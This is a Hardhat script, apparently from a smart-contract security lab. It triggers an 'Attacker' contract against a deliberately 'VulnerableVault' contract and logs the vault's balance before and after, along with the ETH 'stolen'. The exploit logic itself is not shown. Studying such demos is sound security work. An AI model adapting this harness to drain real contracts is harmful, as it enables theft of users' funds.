import { network } from "hardhat";

async function main() {
  const { ethers } = await network.connect();
  const signers = await ethers.getSigners();

  const vault = await ethers.getContractAt(
    "VulnerableVault",
    "0xD9E0C0b854a8c43810DBcE04c30404613Ec7e7d3"
  );
  const attackerContract = await ethers.getContractAt(
    "Attacker",
    "0x6390D8D5F7ad8FbCEfcC59e88e58bef9c2eA8E15",
    signers[3]
  );

  const vaultBalanceBefore = await vault.getBalance();
  console.log("Vault balance BEFORE attack:", ethers.formatEther(vaultBalanceBefore), "ETH");

  const tx = await attackerContract.attack({ value: ethers.parseEther("1") });
  await tx.wait();

  const vaultBalanceAfter = await vault.getBalance();
  const stolen = await attackerContract.stolenBalance();

  console.log("Vault balance AFTER attack:", ethers.formatEther(vaultBalanceAfter), "ETH");
  console.log("Attacker contract now holds:", ethers.formatEther(stolen), "ETH");
}

main().catch(console.error);